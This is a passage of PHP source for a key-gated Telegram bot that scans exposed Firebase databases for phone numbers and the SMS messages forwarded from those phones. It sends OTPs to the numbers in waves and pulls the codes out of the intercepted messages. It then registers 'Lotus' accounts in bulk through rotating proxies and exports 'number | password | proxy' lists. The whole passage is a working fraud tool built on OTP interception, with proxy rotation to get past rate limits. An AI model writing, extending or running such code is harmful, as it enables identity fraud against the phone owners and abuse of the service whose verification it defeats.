                    $term['devices'][$i]['status'] = 'registering';
                    $newlyFound[$i] = $otp;
                    $stateChanged = true;
                    break;
                }
            }

            $allKeys = array_values(array_unique(array_merge($seen, array_map('strval', array_keys($msgs)))));
            if (count($allKeys) > 300) $allKeys = array_slice($allKeys, -300);
            $term['devices'][$i]['seen_keys'] = $allKeys;
        }
    }

    if ($stateChanged) {
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }

    if (!empty($newlyFound)) {
        $regAttempts = max(1, $proxyCount > 0 ? min($proxyCount, 3) : 1);
        $remainingReg = [];
        foreach ($newlyFound as $i => $otp) {
            $remainingReg[$i] = ['otp' => $otp, 'px' => $term['devices'][$i]['proxy'] ?? null, 'try' => 1];
        }

        $batchUpserts = [];
        $batchProxyLogs = [];

        for ($rTry = 1; $rTry <= $regAttempts && !empty($remainingReg); $rTry++) {
            if (isRunAborted($uid, $runEpoch)) return;

            $mh = curl_multi_init();
            $hs = [];
            foreach ($remainingReg as $i => $info) {
                $px = $info['px'];
                if ($rTry > 1 && $proxyCount > 0) {
                    $basePxIdx = (int)($term['devices'][$i]['proxy_idx'] ?? $i);
                    $px = $proxyPool[($basePxIdx + ($rTry - 1)) % $proxyCount];
                    $term['devices'][$i]['proxy'] = $px;
                }
                $remainingReg[$i]['px'] = $px;
                $hs[$i] = buildLotusRegisterHandle($term['devices'][$i]['phone'], $info['otp'], $activePass, $px);
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
            do {
                if (isRunAborted($uid, $runEpoch)) break;
                $mrc = curl_multi_exec($mh, $active);
                if ($active) curl_multi_select($mh, 0.015);
            } while ($active && $mrc == CURLM_OK);

            $nextReg = [];
            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_multi_remove_handle($mh, $ch);
                curl_close($ch);
                $j = json_decode((string)$r, true);
                $userId = is_array($j) ? ($j['data']['userid'] ?? ($j['data']['user_id'] ?? ($j['userid'] ?? ($j['user_id'] ?? null)))) : null;
                $okReg = isRegisterSuccessResponse($code, $r, $j);
                $pxUsed = $remainingReg[$i]['px'] ?? null;

                if ($okReg) {
                    $regUid = $userId ?: ($term['devices'][$i]['phone']);
                    $pxLabel = formatProxyLabelForLog($pxUsed);
                    $term['devices'][$i]['status'] = 'completed';
                    $term['devices'][$i]['userid'] = $regUid;
                    $term['devices'][$i]['proxy'] = $pxUsed;
                    $term['success']++;
                    $entry = ['phone' => $term['devices'][$i]['phone'], 'password' => $activePass];
                    $newCreatedUpserts[] = $entry;
                    $batchUpserts[] = $entry;
                    $pxLogItem = ['id' => $term['devices'][$i]['phone'], 'proxy' => $pxUsed];
                    $newProxyLogs[] = $pxLogItem;
                    $batchProxyLogs[] = $pxLogItem;
                    logAccount($term['devices'][$i]['phone'], $regUid, $uid, $activePass, $pxLabel);
                } elseif ($rTry < $regAttempts && ($code === 0 || $code >= 500 || $code === 429)) {
                    $nextReg[$i] = $remainingReg[$i];
                } else {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                    $term['devices'][$i]['error'] = 'REJECT';
                }
            }
            curl_multi_close($mh);
            $remainingReg = $nextReg;
        }

        if (!empty($batchUpserts)) {
            upsertAccountsBulk($uid, $batchUpserts);
        }
        if (!empty($batchProxyLogs)) {
            recordIdProxyLoginBulk($uid, $batchProxyLogs);
        }
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }
}

function runAutoFlow($uid, $chat_id, $urls, $scan_msg_id = null) {
    clearCpassCancelled($uid);
    $runEpoch = getRunEpoch($uid);
    clearUserManualPage($uid);
    $activePass = getUserCustomPassword($uid);
    $rawProxies = loadSavedProxies();

    $start_time = time();
    $all_devices = [];
    $failed_count = 0;
    $working_urls = [];
    $totalUrls = count($urls);
    $scannedCount = 0;
    $lastEdit = 0.0;
    $cancelledMidRun = false;
    $currentHost = '';
    $currentStage = 'SCANNING';

    $pushFbLive = function ($force = false) use ($chat_id, $scan_msg_id, $start_time, &$scannedCount, $totalUrls, &$working_urls, &$failed_count, &$all_devices, &$currentHost, &$currentStage, &$lastEdit) {
        if (!$scan_msg_id) return;
        $nowF = microtime(true);
        if (!$force && ($nowF - $lastEdit) < FB_LIVE_UPDATE_INTERVAL && $scannedCount < $totalUrls) return;
        $lastEdit = $nowF;

        $elapsedScan = max(0, time() - $start_time);
        $timerStr = sprintf('%02d:%02d', floor($elapsedScan / 60), $elapsedScan % 60);
        $rate = $elapsedScan > 0 ? round($scannedCount / $elapsedScan, 1) : (float)$scannedCount;
        $hostDisp = $currentHost !== '' ? substr($currentHost, 0, 28) : 'INIT...';

        edit_premium($chat_id, $scan_msg_id, [
            ['⚡', null], [" LIVE FIREBASE SCAN [⏱ $timerStr] — EVERY 2S\n\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📌', null], [" SCANNED: {$scannedCount}/{$totalUrls} ({$rate}/s) | ⏱ {$elapsedScan}s\n", null],
            ['🟢', null], [" WORKING: " . count($working_urls) . " | ", null],
            ['🔴', null], [" FAILED: {$failed_count}\n", null],
            ['📱', null], [" DEVICES FOUND: " . count($all_devices) . "\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['🔄', null], [" STAGE: {$currentStage}\n", null],
            ['🔗', null], [" HOST: <code>" . htmlspecialchars($hostDisp, ENT_QUOTES, 'UTF-8') . "</code>", null],
        ], cancelKeyboard());
    };

    if (!$scan_msg_id) {
        $m = send_premium($chat_id, [
            ['⚡', null], [" LIVE FIREBASE SCAN [⏱ 00:00] — EVERY 2S\n\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📌', null], [" SCANNED: 0/{$totalUrls} | ⏱ 0s\n", null],
            ['🟢', null], [" WORKING: 0 | ", null],
            ['🔴', null], [" FAILED: 0\n", null],
            ['📱', null], [" DEVICES FOUND: 0\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['🔄', null], [" STAGE: STARTING...", null],
        ], cancelKeyboard());
        $scan_msg_id = $m['result']['message_id'] ?? null;
    } else {
        $pushFbLive(true);
    }

    foreach (array_chunk($urls, FB_SCAN_CONCURRENCY, true) as $batchUrls) {
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        $lastUrl = end($batchUrls);
        $currentHost = (string)(parse_url((string)$lastUrl, PHP_URL_HOST) ?: $lastUrl);
        $currentStage = 'BATCH SCAN';
        $pushFbLive(false);

        $batchRes = fastBatchScanFirebases(
            $batchUrls,
            FB_SCAN_TIMEOUT,
            FB_SCAN_CONCURRENCY,
            $uid,
            $runEpoch,
            function ($stageName, $doneSub, $totalSub) use (&$currentStage, $pushFbLive) {
                $currentStage = "{$stageName} ({$doneSub}/{$totalSub})";
                $pushFbLive(false);
            }
        );

        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        foreach ($batchUrls as $idx => $url) {
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }
            $scannedCount++;
            $currentHost = (string)(parse_url((string)$url, PHP_URL_HOST) ?: $url);
            $scan = $batchRes[$idx] ?? ['ok'=>false, 'devices'=>[]];
            if (!empty($scan['ok'])) {
                $working_urls[] = $url;
                saveFirebaseUrl($url);
                foreach ($scan['devices'] as $cid => $d) {
                    $d['base_url'] = $url;
                    $all_devices[$url . ':::' . $cid] = $d;
                }
            } else {
                $failed_count++;
            }
            $pushFbLive(false);
        }

        $pushFbLive(false);
    }

    if ($cancelledMidRun || isRunAborted($uid, $runEpoch)) {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        return;
    }

    $pushFbLive(true);

    if ($scan_msg_id) {
        $elapsedStep2 = max(0, time() - $start_time);
        $t2 = sprintf('%02d:%02d', floor($elapsedStep2 / 60), $elapsedStep2 % 60);
        edit_premium($chat_id, $scan_msg_id, [
            ['🌐', null], [" STEP 2/4: CHECKING " . count($rawProxies) . " PROXIES... [⏱ $t2]\n\n", null],
            ['🟢', null], [" WORKING FB: " . count($working_urls) . " | 📱 FOUND: " . count($all_devices) . "\n", null],
            ['⏱', null], [" ELAPSED: {$elapsedStep2}s", null],
        ], cancelKeyboard());
    }

    $proxyPool = !empty($rawProxies) ? getActiveProxyPool($rawProxies, $uid, $chat_id, $scan_msg_id, $start_time, $runEpoch) : [];
    $proxyCount = count($proxyPool);

    if ($cancelledMidRun || isRunAborted($uid, $runEpoch)) {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        return;
    }

    if (empty($all_devices)) {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        send_premium($chat_id, [['❌', null], [' NO VALID DEVICES FOUND IN ANY FIREBASE', null]], mainMenuKeyboard($uid));
        return;
    }

    $devices = [];
    $alreadyDone = 0;
    foreach ($all_devices as $cid => $d) {
        if (!isPhoneRegistered($uid, $d['phone'])) $devices[$cid] = $d;
        else $alreadyDone++;
    }
    unset($all_devices);

    $total = count($devices);
    if ($total === 0) {
        if ($scan_msg_id) @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
        if ($alreadyDone > 0) send_premium($chat_id, [['⭐', null], [" NO NEW DEVICES FOUND (ALL ALREADY REGISTERED)", null]], mainMenuKeyboard($uid));
        else send_premium($chat_id, [['❌', null], [" NO VALID PHONE NUMBERS FOUND", null]], mainMenuKeyboard($uid));
        return;
    }

    if (MAX_DEVICES_PER_RUN > 0) {
        $devices = array_slice($devices, 0, MAX_DEVICES_PER_RUN, true);
    }
    $list = [];
    $devIdx = 0;
    foreach ($devices as $cid => $d) {
        $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
        $assignedProxy = $proxyCount > 0 ? $proxyPool[$devIdx % $proxyCount] : null;
        $list[] = [
            'cid'=>$cleanCid,'phone'=>$d['phone'],'name'=>$d['name']??$cleanCid,'base_url'=>$d['base_url'],
            'proxy'=>$assignedProxy,'proxy_idx'=>$devIdx,
            'status'=>'pending','userid'=>'','error'=>'','otp'=>'',
            'baseline'=>[],'seen_keys'=>[],'otp_sent_at'=>0
        ];
        $devIdx++;
    }
    $totalPages = count(computePages(count($list)));

    if ($scan_msg_id) {
        @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    $term = [
        'chat_id'=>$chat_id,'uid'=>$uid,'url'=>implode(',', array_slice($working_urls, 0, 50)),
        'total'=>count($list),'current_page'=>0,
        'done'=>0,'success'=>0,'failed'=>0,'devices'=>$list,'msg_id'=>null,
        'cancelled'=>false,'completed'=>false,'started_at'=>time(),
    ];
    unset($list, $devices);
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    $baselineRaw = multiGetJson($baselineUrls, 3.0, BATCH_SIZE, $uid, $runEpoch);
    if (isRunAborted($uid, $runEpoch)) return;

    foreach ($baselineRaw as $i => $msgs) {
        if (is_array($msgs)) {
            $keys = array_slice(array_map('strval', array_keys($msgs)), -250);
            $term['devices'][$i]['baseline'] = $keys;
            $term['devices'][$i]['seen_keys'] = $keys;
        }
    }
    unset($baselineUrls, $baselineRaw);
    setTerminalState($uid, $term);

    /* ================= WAVE PIPELINE: SEND OTP ON WAVE N WHILE POLLING/REGISTERING EARLIER WAVES ================= */
    $allIndices = array_keys($term['devices']);
    $waves = array_chunk($allIndices, max(1, (int)OTP_WAVE_SIZE));
    $queuedForOtpPoll = [];
    $newCreatedUpserts = [];
    $newProxyLogs = [];

    foreach ($waves as $waveIdx) {
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        // Pichle waves ke OTP check + register chalao jab is wave par OTP bheja jaye
        if (!empty($queuedForOtpPoll)) {
            pollAndRegisterActiveWaveIndices(
                $queuedForOtpPoll,
                $term,
                $proxyPool,
                $proxyCount,
                $activePass,
                $uid,
                $newCreatedUpserts,
                $newProxyLogs,
                $runEpoch
            );
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }
        }

        // Ab is wave (e.g. 12 numbers) par OTP send + sent karo
        sendOtpForWaveIndices($waveIdx, $term, $proxyPool, $proxyCount, $uid, $runEpoch);
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        foreach ($waveIdx as $idx) {
            if (!in_array($idx, $queuedForOtpPoll, true)) {
                $queuedForOtpPoll[] = $idx;
            }
        }

        // Turant ek quick OTP check + register pass taaki agle wave se pehle hi pichla wave progress kare
        pollAndRegisterActiveWaveIndices(
            $queuedForOtpPoll,
            $term,
            $proxyPool,
            $proxyCount,
            $activePass,
            $uid,
            $newCreatedUpserts,
            $newProxyLogs,
            $runEpoch
        );
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        // Jo numbers completed ho chuke hain unhe active poll list se hatao
        $stillActive = [];
        foreach ($queuedForOtpPoll as $qIdx) {
            if (($term['devices'][$qIdx]['status'] ?? '') !== 'completed') {
                $stillActive[] = $qIdx;
            }
        }
        $queuedForOtpPoll = $stillActive;
    }

    if (!$cancelledMidRun && POST_OTP_WAIT_SECONDS > 0 && !empty($queuedForOtpPoll)) {
        $settleEnd = time() + POST_OTP_WAIT_SECONDS;
        $lastSettleRender = microtime(true);
        while (time() < $settleEnd) {
            if (isRunAborted($uid, $runEpoch)) {
                $cancelledMidRun = true;
                break;
            }
            if ((microtime(true) - $lastSettleRender) >= PROGRESS_INTERVAL) {
                renderTerminal($uid, false, true);
                $lastSettleRender = microtime(true);
            }
            usleep(200000);
        }
    }

    $waitStart = time();
    $lastTermRender = microtime(true);

    while (!$cancelledMidRun && (time() - $waitStart) < OTP_POLL_SECONDS) {
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        $activeIndices = [];
        foreach ($term['devices'] as $i => $dev) {
            if (($dev['status'] ?? '') === 'waiting_otp' || ($dev['status'] ?? '') === 'registering') {
                $activeIndices[] = $i;
            }
        }
        if (empty($activeIndices)) break;

        pollAndRegisterActiveWaveIndices(
            $activeIndices,
            $term,
            $proxyPool,
            $proxyCount,
            $activePass,
            $uid,
            $newCreatedUpserts,
            $newProxyLogs,
            $runEpoch
        );
        if (isRunAborted($uid, $runEpoch)) {
            $cancelledMidRun = true;
            break;
        }

        $nowMicro = microtime(true);
        if (($nowMicro - $lastTermRender) >= PROGRESS_INTERVAL) {
            renderTerminal($uid, false, true);
            $lastTermRender = $nowMicro;
        }

        if (function_exists('gc_collect_cycles')) @gc_collect_cycles();
        for ($w = 0; $w < 2; $w++) {
            if (isRunAborted($uid, $runEpoch)) { $cancelledMidRun = true; break; }
            usleep(100000);
        }
    }

    $term = getTerminalState($uid);
    if (!$cancelledMidRun && !isRunAborted($uid, $runEpoch)) {
        $finalSuccess = 0;
        $finalFailed = 0;
        foreach ($term['devices'] as $i => $dev) {
            if ($dev['status'] === 'completed') {
                $finalSuccess++;
            } else {
                $term['devices'][$i]['status'] = 'failed';
                $term['devices'][$i]['error'] = 'REJECT';
                $finalFailed++;
            }
        }
        $term['success'] = $finalSuccess;
        $term['failed'] = $finalFailed;
        $term['done'] = count($term['devices']);
    } else {
        $cancelledMidRun = true;
    }

    if (!empty($newCreatedUpserts)) {
        upsertAccountsBulk($uid, $newCreatedUpserts);
    }
    if (!empty($newProxyLogs)) {
        recordIdProxyLoginBulk($uid, $newProxyLogs);
    }

    if ($cancelledMidRun) return;

    $term['completed'] = true;
    $term['cancelled'] = false;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $s = $term['success'] ?? 0; $f = $term['failed'] ?? 0; $t = $term['total'] ?? 0;

    if ($s > 0) {
        $successful_lines = [];
        foreach ($term['devices'] as $d) {
            if ($d['status'] === 'completed') {
                $ipShow = formatProxyLabelForLog($d['proxy'] ?? null);
                $successful_lines[] = $d['phone'] . ' | ' . $activePass . ' | ' . $ipShow;
            }
        }
        if (!empty($successful_lines)) {
            $tmp_file = DATA_DIR . '/success_' . $uid . '_' . time() . '.txt';
            file_put_contents($tmp_file, implode("\n", $successful_lines) . "\n");
            sendDocument($chat_id, $tmp_file, "✅ <b>Successfully Registered Accounts</b> (" . count($successful_lines) . ")\n\nFormat: <code>number | password | proxy_ip</code>");
            @unlink($tmp_file);
        }
    }

    send_premium($chat_id, [
        ['⭐', null], [($s > 0 ? " AUTO REGISTER COMPLETE\n" : " AUTO REGISTER FAILED\n"), null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $t\n", null],
        ['✅', null], [" SUCCESS: $s\n", null],
        ['❌', null], [" REJECT: $f\n", null],
        ['💼', null], [" TOTAL ACCOUNTS: " . getAccountCount($uid) . "\n\n", null],
        ['👇', null], [" USE 'ACC' -> 'MY ACCOUNTS' TO DOWNLOAD ALL", null],
    ], mainMenuKeyboard($uid));
}

if (!defined('BOT_LIB_ONLY')) {
    ensureSideMenuCommands();
    $input = file_get_contents('php://input');
    $update = json_decode($input, true);
    if (!$update) exit;
    try {
        if (isset($update['chat_member'])) handleChatMember($update['chat_member']);
        elseif (isset($update['callback_query'])) handleCallback($update['callback_query']);
        elseif (isset($update['message'])) handleMessage($update['message']);
    } catch (Throwable $e) { error_log('Bot err: ' . $e->getMessage()); }
}

function handleChatMember($cm) {
    $uid = $cm['new_chat_member']['user']['id'] ?? null;
    $st = $cm['new_chat_member']['status'] ?? '';
    if (!$uid) return;
    if (in_array($st, ['left','kicked'])) { setVerified($uid, false); clearState($uid); }
}

function handleCallback($cb) {
    $uid = $cb['from']['id'];
    $name = trim(($cb['from']['first_name'] ?? '') . ' ' . ($cb['from']['last_name'] ?? '')) ?: 'User';
    $username = $cb['from']['username'] ?? '';
    $data = $cb['data'] ?? '';
    $cb_id = $cb['id'];
    $chat_id = $cb['message']['chat']['id'];
    ensureUser($uid, $name, $username);

    if ($data === 'check_membership') {
        if (checkForceJoin($uid, true)) {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'✅ Verified!','show_alert'=>false]);
            @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$cb['message']['message_id']]);
            sendWelcome($chat_id, $uid, $name);
        } else {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'⚠️ Channel join nahi kiya!','show_alert'=>false]);
        }
        return;
    }

    if (preg_match('/^(term_page|login_page|cpass_page):(\d+)$/', $data, $m)) {
        $target = (int)$m[2];
        $s = getTerminalState($uid);
        if ($s) {
            $totalCount = isset($s['items']) ? count($s['items']) : ($s['total'] ?? 0);
            $totalPages = count(computePages($totalCount));
            $target = max(0, min($totalPages-1, $target));
            setUserManualPage($uid, $target);
            $prefix = $s['page_prefix'] ?? $m[1];
            $parts = terminalParts($s, $target, !empty($s['completed']) || !empty($s['cancelled']));
            $kb = terminalKeyboard($target, $totalPages, !empty($s['completed']) || !empty($s['cancelled']), $prefix);
            edit_premium($chat_id, $cb['message']['message_id'], $parts, $kb);
        }
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'📄 Page ' . ($target+1),'show_alert'=>false]);
        return;
    }

    if ($data === 'term_cancel') {
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'🛑 Force Cancelling...','show_alert'=>false]);
        triggerStrongCancel($uid, $chat_id, mainMenuKeyboard($uid));
        return;
    }

    tg('answerCallbackQuery', ['callback_query_id'=>$cb_id]);
}

function handleMessage($msg) {
    $uid = $msg['from']['id'];
    $name = trim(($msg['from']['first_name'] ?? '') . ' ' . ($msg['from']['last_name'] ?? '')) ?: 'User';
    $username = $msg['from']['username'] ?? '';
    $chat_id = $msg['chat']['id'];
    $text = trim($msg['text'] ?? '');
    $doc = $msg['document'] ?? null;

    if ($text === '' && empty($doc['file_id'])) return;

    $isCancelCmd = ($text !== '' && (
        $text === '/cancel' ||
        mb_strtoupper($text, 'UTF-8') === 'CANCEL' ||
        $text === math_font('CANCEL')
    ));

    if ($isCancelCmd) {
        triggerStrongCancel($uid, $chat_id, mainMenuKeyboard($uid));
        return;
    }

    if ($text !== '' && preg_match('/^\/start/', $text)) { handleStart($uid, $name, $username, $chat_id); return; }

    ensureUser($uid, $name, $username);

    $settings = getSettings();
    if (!empty($settings['maintenance']) && !isAdmin($uid)) {
        send_premium($chat_id, [['🛠️', null], [' MAINTENANCE MODE', null]]);
        return;
    }

    $isMenuAction = in_array($text, [
        math_font('AD NEW PROXY'), 'AD NEW PROXY',
        math_font('ADD NEW PROXY'), 'ADD NEW PROXY',
        math_font('CHECK PROXY'), 'CHECK PROXY',
        math_font('REMOVE ALL PROXY'), 'REMOVE ALL PROXY',
        math_font('PROXY LOGIN LOG'), 'PROXY LOGIN LOG',
        math_font('CHECK LOGIN'), 'CHECK LOGIN',
        math_font('ACC'), 'ACC',
        math_font('CHANGE PASSWORD'), 'CHANGE PASSWORD',
        math_font('CUSTOM PASS'), 'CUSTOM PASS',
        math_font('CREATE ACCOUNT'), 'CREATE ACCOUNT',
        math_font('AUTO MODE'), 'AUTO MODE',
        math_font('MY ACCOUNTS'), 'MY ACCOUNTS',
        math_font('RESTORE ACCOUNTS'), 'RESTORE ACCOUNTS',
        math_font('EXPORT NUMBERS'), 'EXPORT NUMBERS',
        math_font('RESET'), 'RESET',
        math_font('KEY'), 'KEY',
        math_font('ENTER KEY'), 'ENTER KEY',
        math_font('GEN KEY'), 'GEN KEY',
        math_font('LIST KEYS'), 'LIST KEYS',
        math_font('DEL KEY'), 'DEL KEY',
        '/cancel', '/addproxy', '/checkproxy', '/login', '/acc', '/changepass', '/custompass', '/create', '/auto', '/accounts', '/restore', '/exportnums', '/reset', '/key', '/genkey', '/keys', '/delkey'
    ]);
    if (!checkForceJoin($uid, $isMenuAction)) {
        clearState($uid); sendJoinPrompt($chat_id); return;
    }

    $state = getState($uid);
    if ($state) {
        $step = $state['step'] ?? '';
        if ($step === 'awaiting_proxy_input' && !empty($doc['file_id'])) {
            handleAddProxyFileInput($uid, $chat_id, $doc['file_id']); return;
        }
        if ($step === 'awaiting_restore_files' && !empty($doc['file_id'])) {
            handleRestoreFileInput($uid, $chat_id, $doc['file_id'], $doc['file_name'] ?? ''); return;
        }
        if ($step === 'awaiting_fb_url' && !empty($doc['file_id'])) {
            handleFbFileInput($uid, $chat_id, $doc['file_id']); return;
        }
        if ($step === 'awaiting_login_numbers' && !empty($doc['file_id'])) {
            handleLoginFileInput($uid, $chat_id, $doc['file_id']); return;
        }
        if ($step === 'awaiting_cpass_numbers' && !empty($doc['file_id'])) {
            handleChangePassFileInput($uid, $chat_id, $doc['file_id']); return;
        }
        if ($text !== '') {
            if ($step === 'proxy_menu') {
                if (in_array($text, ['ADD NEW PROXY', math_font('ADD NEW PROXY')])) {
                    handleAddNewProxyPrompt($uid, $chat_id); return;
                }
                if (in_array($text, ['CHECK PROXY', math_font('CHECK PROXY')])) {
                    handleCheckProxies($uid, $chat_id); return;
                }
                if (in_array($text, ['REMOVE ALL PROXY', math_font('REMOVE ALL PROXY')])) {
                    handleRemoveAllProxies($uid, $chat_id); return;
                }
                if (in_array($text, ['PROXY LOGIN LOG', math_font('PROXY LOGIN LOG')])) {
                    handleProxyLoginLogView($uid, $chat_id); return;
                }
            }
            if ($step === 'key_menu') {
                if (in_array($text, ['ENTER KEY', math_font('ENTER KEY')])) {
                    handleKeyPrompt($uid, $chat_id); return;
                }
                if (in_array($text, ['GEN KEY', math_font('GEN KEY')])) {
                    if (!isAdmin($uid)) { send_premium($chat_id, [['❌', null], [' ADMIN ONLY.', null]], keySubMenuKeyboard($uid)); return; }
                    handleAdminGenKeyStart($uid, $chat_id); return;
                }
                if (in_array($text, ['LIST KEYS', math_font('LIST KEYS')])) {
                    if (!isAdmin($uid)) { send_premium($chat_id, [['❌', null], [' ADMIN ONLY.', null]], keySubMenuKeyboard($uid)); return; }
                    handleAdminListKeys($uid, $chat_id); return;
                }
                if (in_array($text, ['DEL KEY', math_font('DEL KEY')])) {
                    if (!isAdmin($uid)) { send_premium($chat_id, [['❌', null], [' ADMIN ONLY.', null]], keySubMenuKeyboard($uid)); return; }
                    handleAdminDelKeyStart($uid, $chat_id); return;
                }
            }
            if ($step === 'acc_menu') {
                if (in_array($text, ['CREATE ACCOUNT', math_font('CREATE ACCOUNT')])) {
                    handleCreateStart($uid, $chat_id); return;
                }
                if (in_array($text, ['CHANGE PASSWORD', math_font('CHANGE PASSWORD')])) {
                    handleChangePassStart($uid, $chat_id); return;
                }
                if (in_array($text, ['MY ACCOUNTS', math_font('MY ACCOUNTS')])) {
                    clearState($uid); handleMyAccounts($uid, $chat_id); return;
                }
                if (in_array($text, ['RESTORE ACCOUNTS', math_font('RESTORE ACCOUNTS')])) {
                    handleRestoreStart($uid, $chat_id); return;
                }
                if (in_array($text, ['CUSTOM PASS', math_font('CUSTOM PASS')])) {
                    handleCustomPassStart($uid, $chat_id); return;
                }
            }
            if ($step === 'awaiting_proxy_input')    { handleAddProxyTextInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_restore_files' && in_array(mb_strtoupper($text, 'UTF-8'), ['DONE', 'FINISH', '/DONE'], true)) {
                handleRestoreDone($uid, $chat_id); return;
            }
            if ($step === 'awaiting_custom_pass')    { handleCustomPassInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_phone')          { handlePhoneInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_otp')            { handleOtpInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_fb_url')         { handleFbUrlInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_login_numbers')  { handleLoginNumbersInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_login_password') { handleLoginPasswordInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_numbers')  { handleChangePassNumbersInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_old_bulk') { handleChangePassOldBulkInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_new')      { handleChangePassNewInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_user_key')       { handleUserKeyInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_gen_key')        { handleAdminGenKeyInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_del_key')        { handleAdminDelKeyInput($uid, $chat_id, $text); return; }
        }
    }

    if ($text === '') return;

    if (in_array($text, ['/key', 'KEY', math_font('KEY')])) {
        handleKeyMenu($uid, $chat_id); return;
    }

    if (in_array($text, ['ENTER KEY', math_font('ENTER KEY')])) {
        handleKeyPrompt($uid, $chat_id); return;
    }

    if (in_array($text, ['/genkey', 'GEN KEY', math_font('GEN KEY')])) {
        if (!isAdmin($uid)) { send_premium($chat_id, [['❌', null], [' ADMIN ONLY.', null]], mainMenuKeyboard($uid)); return; }
        handleAdminGenKeyStart($uid, $chat_id); return;
    }

    if (in_array($text, ['/keys', 'LIST KEYS', math_font('LIST KEYS')])) {
        if (!isAdmin($uid)) { send_premium($chat_id, [['❌', null], [' ADMIN ONLY.', null]], mainMenuKeyboard($uid)); return; }
        handleAdminListKeys($uid, $chat_id); return;
    }

    if (in_array($text, ['/delkey', 'DEL KEY', math_font('DEL KEY')])) {
        if (!isAdmin($uid)) { send_premium($chat_id, [['❌', null], [' ADMIN ONLY.', null]], mainMenuKeyboard($uid)); return; }
        handleAdminDelKeyStart($uid, $chat_id); return;
    }

    if (!hasValidKey($uid)) {
        sendKeyRequiredPrompt($chat_id, $uid);
        return;
    }

    if (in_array($text, ['/addproxy', 'AD NEW PROXY', math_font('AD NEW PROXY')])) {
        handleAddProxyStart($uid, $chat_id); return;
    }
    if (in_array($text, ['ADD NEW PROXY', math_font('ADD NEW PROXY')])) {
        handleAddNewProxyPrompt($uid, $chat_id); return;
    }
    if (in_array($text, ['/checkproxy', 'CHECK PROXY', math_font('CHECK PROXY')])) {
        handleCheckProxies($uid, $chat_id); return;
    }
    if (in_array($text, ['REMOVE ALL PROXY', math_font('REMOVE ALL PROXY')])) {
        handleRemoveAllProxies($uid, $chat_id); return;
    }
    if (in_array($text, ['PROXY LOGIN LOG', math_font('PROXY LOGIN LOG')])) {
        handleProxyLoginLogView($uid, $chat_id); return;
    }
    if (in_array($text, ['/acc', 'ACC', math_font('ACC')])) {
        handleAccMenu($uid, $chat_id); return;
    }
    if (in_array($text, ['/restore', 'RESTORE ACCOUNTS', math_font('RESTORE ACCOUNTS')])) {
        handleRestoreStart($uid, $chat_id); return;
    }
    if (in_array($text, ['/reset', 'RESET', math_font('RESET')])) {
        handleResetCommand($uid, $chat_id); return;
    }
    if (in_array($text, ['/exportnums', 'EXPORT NUMBERS', math_font('EXPORT NUMBERS')])) {
        clearState($uid); handleExportUniqueNumbers($uid, $chat_id); return;
    }
    if (in_array($text, ['/custompass', 'CUSTOM PASS', math_font('CUSTOM PASS')])) {
        handleCustomPassStart($uid, $chat_id); return;
    }
    if (in_array($text, ['/changepass', 'CHANGE PASSWORD', math_font('CHANGE PASSWORD')])) {
        handleChangePassStart($uid, $chat_id); return;
    }
